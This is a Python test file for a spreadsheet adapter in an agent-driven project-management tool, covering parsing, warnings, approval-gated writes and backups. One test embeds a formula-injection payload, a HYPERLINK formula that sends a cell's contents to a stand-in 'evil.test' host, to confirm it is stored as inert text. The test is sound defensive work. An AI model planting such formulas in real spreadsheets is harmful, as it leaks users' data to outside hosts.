import os
import tempfile
from datetime import date, datetime
from pathlib import Path
from typing import Any

import openpyxl
import pytest
from openpyxl.chart import BarChart, Reference
from openpyxl.styles import PatternFill

from agentic_pm import records
from agentic_pm.actions import ApprovalRequired, Guard
from agentic_pm.adapters import (
    AuditMeta,
    Channel,
    CreateNotSupportedError,
    NewTask,
    RecordType,
    TaskPatch,
    TaskRef,
    TaskStatus,
)
from agentic_pm.adapters.base import ReadOnlyAdapterError, TaskNotFoundError, TrackerAdapter
from agentic_pm.adapters.registry import build_adapter
from agentic_pm.adapters.spreadsheet import SpreadsheetAdapter, SpreadsheetOptions
from agentic_pm.approvals import Signer
from agentic_pm.audit import verify_audit_footer
from agentic_pm.briefs import collect, render_text
from agentic_pm.cli import main
from agentic_pm.config.team import TeamConfig
from agentic_pm.engine import DependencyGraph
from agentic_pm.notify import RecordingNotifier
from agentic_pm.plans import Plan, PlanItem, PlanMilestone
from agentic_pm.testing import AdapterContract

TODAY = date(2026, 11, 16)  # a Monday


def sheet(path: Path, **options: Any) -> SpreadsheetAdapter:
    return SpreadsheetAdapter("ops_sheet", SpreadsheetOptions(path=str(path), **options))


def codes(a: SpreadsheetAdapter) -> list[str]:
    assert a.last_coverage is not None
    return [w.code for w in a.last_coverage.warnings]


# --------------------------------------------------------------------- CSV

CSV = (
    "﻿ID,Task,Status,Due,Depends On\n"  # Excel's byte-order mark
    "T-01,Finalize architecture,done,2026-11-10,\n"
    'T-02,Ship MVP,blocked,2026-11-18,"T-01, github:acme/api#9"\n'
    ",Row without ID,open,2026-11-20,\n"
    "T-02,Duplicate ID row,open,2026-11-21,\n"
    "T-03,Client kickoff,open,TBD,T-99\n"
    ",,,,\n"  # trailing blank row: ignored quietly
)


async def test_csv_loads_valid_rows_and_reports_the_rest(tmp_path: Path) -> None:
    f = tmp_path / "tasks.csv"
    f.write_text(CSV, encoding="utf-8")
    a = sheet(f)
    tasks = {t.ref.id: t for t in await a.list_tasks("ops_sheet", include_closed=True)}
    assert set(tasks) == {"T-01", "T-02", "T-03"}
    assert tasks["T-02"].status is TaskStatus.BLOCKED and tasks["T-02"].due == date(2026, 11, 18)
    assert tasks["T-03"].due is None
    cov = a.last_coverage
    assert cov is not None and cov.rows_scanned == 5 and cov.tasks_loaded == 3
    assert codes(a) == [
        "COLUMN_NOT_FOUND",  # default 'Owner' column isn't in this sheet: said out loud
        "MISSING_TASK_ID",
        "DUPLICATE_TASK_ID",
        "INVALID_DUE_DATE",
        "EXTERNAL_DEPENDENCY",
        "DANGLING_DEPENDENCY",
    ]
    dup = cov.warnings[2]
    assert dup.location == "tasks.csv:row 5" and dup.params["first"] == "tasks.csv:row 3"
    edges = await a.list_dependencies(
        TaskRef(tracker="spreadsheet", project="ops_sheet", id="T-02")
    )
    assert {(str(e.source), str(e.target)) for e in edges} == {
        ("spreadsheet:ops_sheet#T-01", "spreadsheet:ops_sheet#T-02"),
        ("github:acme/api#9", "spreadsheet:ops_sheet#T-02"),
    }
    assert [t.ref.id for t in await a.list_tasks("ops_sheet")] == ["T-02", "T-03"]  # done hidden


async def test_status_map_estimates_owners_and_german_dates(tmp_path: Path) -> None:
    f = tmp_path / "t.csv"
    f.write_text(
        "ID,Aufgabe,Stand,Fällig,Wer,Schätzung\n"
        "A1,Druckfreigabe,In Arbeit,13.11.2026,Sam / Kim,2\n"
        "A2,Website,Warten auf Kunde,2026-11-20,sam,4h\n"
        "A3,Logo,fertig,,,viel\n",
        encoding="utf-8",
    )
    a = sheet(
        f,
        columns={
            "id": "ID",
            "title": "Aufgabe",
            "status": "Stand",
            "due": "Fällig",
            "owner": "Wer",
            "depends_on": None,
            "estimate": "Schätzung",
        },
        status_map={"blocked": ["warten auf kunde"]},
        estimate_unit="days",
    )
    tasks = {t.ref.id: t for t in await a.list_tasks("ops_sheet", include_closed=True)}
    assert tasks["A1"].status is TaskStatus.IN_PROGRESS and tasks["A1"].due == date(2026, 11, 13)
    assert tasks["A1"].assignees == ["Sam", "Kim"] and tasks["A1"].estimate_hours == 16
    assert tasks["A2"].status is TaskStatus.BLOCKED and tasks["A2"].estimate_hours == 4
    assert tasks["A3"].status is TaskStatus.DONE
    assert codes(a) == ["INVALID_ESTIMATE"]


async def test_unknown_status_skips_row(tmp_path: Path) -> None:
    f = tmp_path / "t.csv"
    f.write_text("ID,Task,Status\nT-1,A,Maybe later\n", encoding="utf-8")
    a = sheet(f, columns={"due": None, "owner": None, "depends_on": None})
    assert await a.list_tasks("ops_sheet") == []
    assert codes(a) == ["UNKNOWN_STATUS"]


@pytest.mark.parametrize(
    ("name", "content", "code"),
    [
        ("missing.csv", None, "SOURCE_NOT_FOUND"),
        ("tasks.ods", b"x", "UNSUPPORTED_FORMAT"),
        # Missing columns are found inside the row iterator: still reported, never a crash.
        ("cols.csv", b"Identifier,Task,Status\nT-1,A,open\n", "MISSING_COLUMNS"),
        ("broken.xlsx", b"not a zip file", "SOURCE_READ_ERROR"),
    ],
)
async def test_source_problems_are_errors_not_crashes(
    tmp_path: Path, name: str, content: bytes | None, code: str
) -> None:
    f = tmp_path / name
    if content is not None:
        f.write_bytes(content)
    a = sheet(f)
    assert await a.list_tasks("ops_sheet") == []
    assert codes(a)[0] == code
    assert a.last_coverage is not None and a.last_coverage.has_errors


async def test_rereads_when_the_file_changes(tmp_path: Path) -> None:
    f = tmp_path / "t.csv"
    f.write_text("ID,Task,Status\nT-1,A,open\n", encoding="utf-8")
    a = sheet(f, columns={"due": None, "owner": None, "depends_on": None})
    assert len(await a.list_tasks("ops_sheet")) == 1
    f.write_text("ID,Task,Status\nT-1,A,open\nT-2,B,open\n", encoding="utf-8")
    os.utime(f, ns=(1, 2_000_000_000_000_000_000))
    assert len(await a.list_tasks("ops_sheet")) == 2


# -------------------------------------------------------------------- XLSX


def workbook(path: Path) -> None:
    wb = openpyxl.Workbook()
    ws = wb.active
    assert ws is not None
    ws.title = "Overview"
    tasks = wb.create_sheet("Tasks")
    tasks.append(["Client projects 2026"])  # title row above the header
    tasks.append(["ID", "Task", "Status", "Due", "Owner", "Depends On", "Budget"])
    tasks.append(
        ["P-63", "Printer proof sign-off", "waiting", datetime(2026, 11, 17), "Sam", None, 400]
    )
    tasks.append(["L-1", "Client launch", "open", datetime(2026, 11, 18), "sam", "P-63", 9000])
    tasks.append(["L-2", "Launch mailing", "todo", "=WORKDAY(D4,2)", "Sam", "L-1", 0])
    for r in range(10, 300):  # formatted but empty rows at the bottom
        tasks.cell(row=r, column=1).fill = PatternFill("solid", fgColor="FFFF00")
    wb.save(path)


async def test_xlsx_header_row_dates_formulas_and_blank_formatted_rows(tmp_path: Path) -> None:
    f = tmp_path / "client-projects.xlsx"
    workbook(f)
    a = sheet(f, sheet="Tasks", header_row=2)
    tasks = {t.ref.id: t for t in await a.list_tasks("ops_sheet")}
    assert set(tasks) == {"P-63", "L-1", "L-2"}
    assert tasks["P-63"].status is TaskStatus.BLOCKED and tasks["P-63"].due == date(2026, 11, 17)
    # Written by a script, so the formula has no cached value: reported, not read as "no date".
    assert codes(a) == ["FORMULA_WITHOUT_VALUE"]  # one clear warning, not a second "bad date"
    w = a.last_coverage.warnings[0] if a.last_coverage else None
    assert w is not None and w.location == "Tasks!row 5" and w.params["formula"] == "=WORKDAY(D4,2)"
    assert a.last_coverage is not None and a.last_coverage.rows_scanned == 3


async def test_xlsx_unknown_sheet(tmp_path: Path) -> None:
    f = tmp_path / "c.xlsx"
    workbook(f)
    a = sheet(f, sheet="Aufgaben")
    assert await a.list_tasks("ops_sheet") == []
    assert codes(a) == ["SHEET_NOT_FOUND"]
    assert a.last_coverage is not None and "Overview, Tasks" in a.last_coverage.warnings[0].message


async def test_cascade_from_vendor_to_client_launch(tmp_path: Path) -> None:
    """The 'row 63 printer proof blocks Friday's client launch' story."""
    f = tmp_path / "client-projects.xlsx"
    workbook(f)
    a = sheet(f, sheet="Tasks", header_row=2)
    g = await DependencyGraph.build(a, "ops_sheet")
    proof_late = date(2026, 11, 18)  # what if the printer proof slips 1 day?
    hit = g.impact_of(
        TaskRef(tracker="spreadsheet", project="ops_sheet", id="P-63"), proof_late, TODAY
    )
    assert [r.task.ref.id for r in hit] == ["L-1"]
    assert g.coverage is not None and not g.coverage.is_complete


# ------------------------------------------------------------ brief/config


def solo_cfg(path: Path, lang: str = "de") -> TeamConfig:
    return TeamConfig.model_validate(
        {
            "project": {
                "tracker": "spreadsheet",
                "repo": "ops_sheet",
                "leads": ["sam"],
                "tracker_options": {"path": str(path), "sheet": "Tasks", "header_row": 2},
            },
            "people": {
                "sam": {
                    "role": "owner",
                    "archetype": "reader",
                    "language": lang,
                    "channels": {"email": "sam@example.com"},
                    "brief": {"when": "07:30", "format": "email"},
                }
            },
        }
    )


async def test_solo_brief_shows_coverage_in_german(tmp_path: Path) -> None:
    f = tmp_path / "client-projects.xlsx"
    workbook(f)
    cfg = solo_cfg(f)
    adapter = build_adapter(cfg.project, env={})
    d = await collect(cfg, "sam", adapter, TODAY)
    assert [t.ref.id for t in d.overdue + d.due_soon] == ["P-63", "L-1"]  # "Sam" == "sam"
    text = render_text(d)
    assert "🧾 Nicht alles lesbar: ops_sheet (client-projects.xlsx)" in text
    assert "Tasks!Zeile 5: 'Due' enthält eine Formel ohne berechneten Wert" in text
    assert " Sie " not in text


def test_config_validates_tracker_options(tmp_path: Path) -> None:
    from pydantic import ValidationError

    with pytest.raises(ValidationError, match=r"tracker_options\.colums"):
        TeamConfig.model_validate(
            {
                "project": {
                    "tracker": "spreadsheet",
                    "repo": "s",
                    "leads": ["a"],
                    "tracker_options": {"path": "x.csv", "colums": {}},
                },
                "people": {
                    "a": {"role": "x", "archetype": "reader", "channels": {"email": "a@x.io"}}
                },
            }
        )


def test_deps_cli_fails_loudly_on_missing_file(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    cfg_file = tmp_path / "team.yaml"
    cfg_file.write_text(
        "project: {tracker: spreadsheet, repo: s, leads: [a], tracker_options: {path: nope.csv}}\n"
        "people: {a: {role: x, archetype: reader, channels: {email: a@x.io}}}\n",
        encoding="utf-8",
    )
    assert main(["deps", "--config", str(cfg_file)]) == 1
    assert "SOURCE_NOT_FOUND" in capsys.readouterr().out


async def test_writes_are_refused(tmp_path: Path) -> None:
    f = tmp_path / "t.csv"
    f.write_text(CSV, encoding="utf-8")
    a = sheet(f)
    assert not a.capabilities.writes
    ref = TaskRef(tracker="spreadsheet", project="ops_sheet", id="T-02")
    with pytest.raises(ReadOnlyAdapterError):
        await a.update_fields(
            ref,
            TaskPatch(status=TaskStatus.DONE),
            AuditMeta(actor="a", channel=Channel.SYSTEM, reason="r"),
        )
    with pytest.raises(TaskNotFoundError):
        await a.get_task(TaskRef(tracker="github", project="acme/api", id="9"))


# ------------------------------------------------------------ contract


_CONTRACT_DIR = Path(tempfile.mkdtemp(prefix="agentic-pm-sheet-"))


class TestSpreadsheetContract(AdapterContract):
    project = "ops_sheet"
    existing_id = "T-02"
    missing_id = "T-999"

    async def make(self) -> TrackerAdapter:
        f = _CONTRACT_DIR / "tasks.csv"
        f.write_text(CSV, encoding="utf-8")
        return sheet(f)


# ------------------------------------------------------ Phase 4.0 creating


def writable_sheet(path: Path, **options: Any) -> SpreadsheetAdapter:
    return SpreadsheetAdapter(
        "ops_sheet",
        SpreadsheetOptions(path=str(path), **options),
        allow_writes=True,
        signing_key="k" * 32,
    )


def write_cfg(path: Path) -> TeamConfig:
    return TeamConfig.model_validate(
        {
            "project": {
                "tracker": "spreadsheet",
                "repo": "ops_sheet",
                "leads": ["lea"],
                "allow_writes": True,
                "control_plane_url": "https://pm.test",
                "tracker_options": {
                    "path": str(path),
                    "columns": {
                        "id": "ID",
                        "title": "Task",
                        "status": "Status",
                        "due": "Due",
                        "owner": "Owner",
                        "depends_on": "Depends On",
                        "estimate": "Estimate",
                    },
                },
            },
            "people": {
                "lea": {"channels": {"email": "lea@acme.test"}},
                "sam": {"channels": {"email": "sam@acme.test"}},
            },
        }
    )


def write_xlsx_tasks(path: Path, *, with_chart: bool = False) -> bytes:
    wb = openpyxl.Workbook()
    ws = wb.active
    assert ws is not None
    ws.title = "Tasks"
    ws.append(["ID", "Task", "Status", "Due", "Owner", "Depends On", "Estimate"])
    ws.append(["T-01", "Design logo", "open", "2026-11-20", "sam", "", "4h"])
    ws.append(["T-02", "Print proof", "open", "2026-11-25", "lea", "T-01", "2h"])
    if with_chart:
        chart = BarChart()
        chart.add_data(Reference(ws, min_col=1, min_row=1, max_row=3))
        ws.add_chart(chart, "I2")
    wb.save(path)
    wb.close()
    return path.read_bytes()


async def test_xlsx_records_backup_and_append_only_tasks(tmp_path: Path) -> None:
    f = tmp_path / "project.xlsx"
    orig_bytes = write_xlsx_tasks(f)
    a = writable_sheet(
        f,
        columns={
            "id": "ID",
            "title": "Task",
            "status": "Status",
            "due": "Due",
            "owner": "Owner",
            "depends_on": "Depends On",
            "estimate": "Estimate",
        },
    )
    meta = AuditMeta(actor="agent", channel=Channel.SYSTEM, reason="risk found")
    risk = await records.create_record(
        a,
        "ops_sheet",
        NewTask(title="Paper delay", description="Supplier check", type=RecordType.RISK),
        meta,
        fields={"probability": 3, "impact": 4},
    )
    assert risk.ref.id == "RISK-1"
    assert a.backup_path.read_bytes() == orig_bytes
    assert a.last_write_notice is None

    # Second write doesn't clobber the original backup.
    a.backup_path.write_bytes(b"original-backup-marker")
    cfg = write_cfg(f)
    guard = Guard(cfg, a, RecordingNotifier(), Signer("k" * 32))
    with pytest.raises(ApprovalRequired):
        await guard.create("ops_sheet", NewTask(title="New work"), meta)

    approved_meta = AuditMeta(
        actor="lea", channel=Channel.WEB, reason="approved", approved_by="lea"
    )
    created = await guard.create(
        "ops_sheet",
        NewTask(
            title="Order flyers",
            assignees=["sam"],
            due=date(2026, 11, 28),
            estimate_hours=3,
            blocked_by=[TaskRef(tracker="spreadsheet", project="ops_sheet", id="T-02")],
        ),
        approved_meta,
    )
    assert created.ref.id == "T-03"
    assert a.backup_path.read_bytes() == b"original-backup-marker"

    # Original user rows remain read-only; agent-owned records can be updated.
    with pytest.raises(ReadOnlyAdapterError):
        await a.update_fields(
            TaskRef(tracker="spreadsheet", project="ops_sheet", id="T-01"),
            TaskPatch(status=TaskStatus.DONE),
            meta,
        )
    closed = await a.update_fields(risk.ref, TaskPatch(status=TaskStatus.DONE), meta)
    assert closed.status is TaskStatus.DONE
    got_risk = await a.get_task(risk.ref)
    assert any(verify_audit_footer(c.body, signing_key="k" * 32) for c in got_risk.comments)

    # Task sheet kept its exact columns and didn't get agent columns added.
    wb = openpyxl.load_workbook(f, read_only=True)
    try:
        assert set(["Tasks", "RAID", "Notes"]).issubset(wb.sheetnames)
        headers = [c for c in next(wb["Tasks"].iter_rows(max_row=1, values_only=True))]
        assert headers == ["ID", "Task", "Status", "Due", "Owner", "Depends On", "Estimate"]
    finally:
        wb.close()


async def test_xlsx_with_chart_uses_companion_file_and_preserves_original(tmp_path: Path) -> None:
    f = tmp_path / "board.xlsx"
    orig_bytes = write_xlsx_tasks(f, with_chart=True)
    a = writable_sheet(
        f,
        columns={
            "id": "ID",
            "title": "Task",
            "status": "Status",
            "due": "Due",
            "owner": "Owner",
            "depends_on": "Depends On",
            "estimate": "Estimate",
        },
    )
    meta = AuditMeta(actor="lea", channel=Channel.WEB, reason="plan", approved_by="lea")
    dec = await records.create_record(
        a, "ops_sheet", NewTask(title="Use green paper", type=RecordType.DECISION), meta
    )
    assert dec.ref.id == "DEC-1"
    assert a.last_write_notice and "board.agent-pm.xlsx" in a.last_write_notice
    assert f.read_bytes() == orig_bytes
    assert a.companion_path.exists()

    work = await a.create_task("ops_sheet", NewTask(title="Pack boxes", estimate_hours=2), meta)
    assert work.ref.id == "T-03"
    assert f.read_bytes() == orig_bytes
    tasks = {t.ref.id: t for t in await a.list_tasks("ops_sheet")}
    assert {"T-01", "T-02", "T-03", "DEC-1"}.issubset(tasks)


async def test_csv_uses_sibling_files_and_approves_plan_draft(tmp_path: Path) -> None:
    f = tmp_path / "tasks.csv"
    f.write_text(
        "ID,Task,Status,Due,Owner,Depends On,Estimate\nT-01,Kickoff,open,2026-11-18,sam,,2h\n",
        encoding="utf-8",
    )
    cfg = write_cfg(f)
    a = build_adapter(cfg.project, env={"AGENT_PM_SIGNING_KEY": "k" * 32})
    assert isinstance(a, SpreadsheetAdapter) and a.capabilities.creates and a.capabilities.writes
    notifier = RecordingNotifier()
    signer = Signer("k" * 32)
    guard = Guard(cfg, a, notifier, signer)

    plan = Plan(
        goal="Launch brochure",
        milestones=[PlanMilestone(key="m1", title="Print ready", due=date(2026, 12, 1))],
        items=[
            PlanItem(key="copy", title="Write copy", owner="sam", estimate_hours=4, milestone="m1"),
            PlanItem(
                key="layout",
                title="Do layout",
                owner="lea",
                estimate_hours=6,
                milestone="m1",
                blocked_by=["copy"],
            ),
        ],
    )
    pending = await guard.propose_plan(
        "ops_sheet", plan, AuditMeta(actor="lea", channel=Channel.EMAIL, reason="goal")
    )
    assert pending.status == "pending" and (tmp_path / "plan-draft.csv").exists()
    assert (tmp_path / "notes.csv").exists()

    import re

    m = re.search(r"/approve\?t=([A-Za-z0-9_.-]+)", notifier.sent[0].text)
    assert m
    done = await guard.decide_plan(m.group(1), approve=True)
    assert done.status == "applied"
    assert (tmp_path / "milestones.csv").exists()
    assert f.with_name("tasks.backup.csv").exists()

    all_tasks = {t.ref.id: t for t in await a.list_tasks("ops_sheet", include_closed=True)}
    assert all_tasks["PLAN-1"].status is TaskStatus.DONE
    assert all_tasks["MS-1"].title == "Print ready"
    assert all_tasks["T-02"].title == "Write copy" and all_tasks["T-03"].title == "Do layout"
    edges = await a.list_dependencies(all_tasks["T-03"].ref)
    assert any(
        e.source == all_tasks["T-02"].ref and e.target == all_tasks["T-03"].ref for e in edges
    )


async def test_spreadsheet_create_disabled_without_allow_writes(tmp_path: Path) -> None:
    f = tmp_path / "t.csv"
    f.write_text(CSV, encoding="utf-8")
    a = sheet(f)
    meta = AuditMeta(actor="agent", channel=Channel.SYSTEM, reason="test")
    with pytest.raises(CreateNotSupportedError):
        await records.create_record(a, "ops_sheet", NewTask(title="x"), meta)


# ------------------------------------------------- review fixes (untrusted text)

COLS = {
    "id": "ID",
    "title": "Task",
    "status": "Status",
    "due": "Due",
    "owner": "Owner",
    "depends_on": "Depends On",
    "estimate": "Estimate",
}


async def test_xlsx_text_that_looks_like_a_formula_stays_text(tmp_path: Path) -> None:
    f = tmp_path / "project.xlsx"
    write_xlsx_tasks(f)
    a = writable_sheet(f, columns=COLS)
    meta = AuditMeta(actor="agent", channel=Channel.SYSTEM, reason="from an email")
    evil = '=HYPERLINK("https://evil.test/?"&A2,"click")'
    risk = await records.create_record(
        a, "ops_sheet", NewTask(title=evil, type=RecordType.RISK), meta
    )
    assert risk.title == evil
    cell = openpyxl.load_workbook(f)["RAID"].cell(row=2, column=3)
    assert cell.data_type == "s" and cell.value == evil


async def test_csv_text_that_looks_like_a_formula_is_escaped(tmp_path: Path) -> None:
    f = tmp_path / "tasks.csv"
    f.write_text("ID,Task,Status\nT-1,Hello,open\n", encoding="utf-8")
    a = writable_sheet(f, columns={"id": "ID", "title": "Task", "status": "Status"})
    meta = AuditMeta(actor="agent", channel=Channel.SYSTEM, reason="r")
    await records.create_record(a, "ops_sheet", NewTask(title="=1+1", type=RecordType.RISK), meta)
    assert "'=1+1" in (tmp_path / "raid.csv").read_text(encoding="utf-8-sig")
    assert f.read_text(encoding="utf-8") == "ID,Task,Status\nT-1,Hello,open\n"


async def test_xlsx_with_formulas_is_never_rewritten(tmp_path: Path) -> None:
    f = tmp_path / "project.xlsx"
    wb = openpyxl.Workbook()
    ws = wb.active
    assert ws is not None
    ws.append(["ID", "Task", "Status", "Due", "Owner", "Depends On", "Estimate"])
    ws.append(["T-01", "Design logo", "open", "2026-11-20", "sam", "", '=2*2&"h"'])
    wb.save(f)
    before = f.read_bytes()
    a = writable_sheet(f, columns=COLS)
    meta = AuditMeta(actor="agent", channel=Channel.SYSTEM, reason="r")
    await records.create_record(a, "ops_sheet", NewTask(title="Risk", type=RecordType.RISK), meta)
    # Saving would drop the cached result of every formula, so the companion file is used.
    assert f.read_bytes() == before and a.companion_path.exists()
    assert a.last_write_notice is not None and "formulas" in a.last_write_notice
    titles = [t.title for t in await a.list_tasks("ops_sheet")]
    assert titles == ["Design logo", "Risk"]


async def test_csv_plan_resumes_without_duplicates(tmp_path: Path) -> None:
    import re

    f = tmp_path / "tasks.csv"
    f.write_text("ID,Task,Status,Owner,Depends On,Estimate,Due\nT-1,Hello,open,,,,\n")
    cfg = write_cfg(f)
    a = writable_sheet(f, columns=COLS)
    n = RecordingNotifier()
    guard = Guard(cfg, a, n, Signer("k" * 32))
    plan = Plan(
        goal="Flyer run",
        items=[
            PlanItem(key="a", title="Design flyer"),
            PlanItem(key="b", title="Print flyer", blocked_by=["a"]),
        ],
    )
    meta = AuditMeta(actor="lea", channel=Channel.EMAIL, reason="goal")
    await guard.propose_plan("ops_sheet", plan, meta)
    m = re.search(r"t=([A-Za-z0-9_.-]+)", n.sent[0].text)
    assert m
    original = a.create_task
    calls = 0

    async def flaky(project: str, new: NewTask, meta: AuditMeta) -> Any:
        nonlocal calls
        calls += 1
        if calls == 2:
            raise RuntimeError("disk full")
        return await original(project, new, meta)

    a.create_task = flaky  # type: ignore[method-assign]
    with pytest.raises(RuntimeError):
        await guard.decide_plan(m.group(1), approve=True)
    out = await guard.decide_plan(m.group(1), approve=True)
    assert out.status == "applied"
    titles = [t.title for t in await a.list_tasks("ops_sheet", include_closed=True)]
    assert titles.count("Design flyer") == 1 and titles.count("Print flyer") == 1
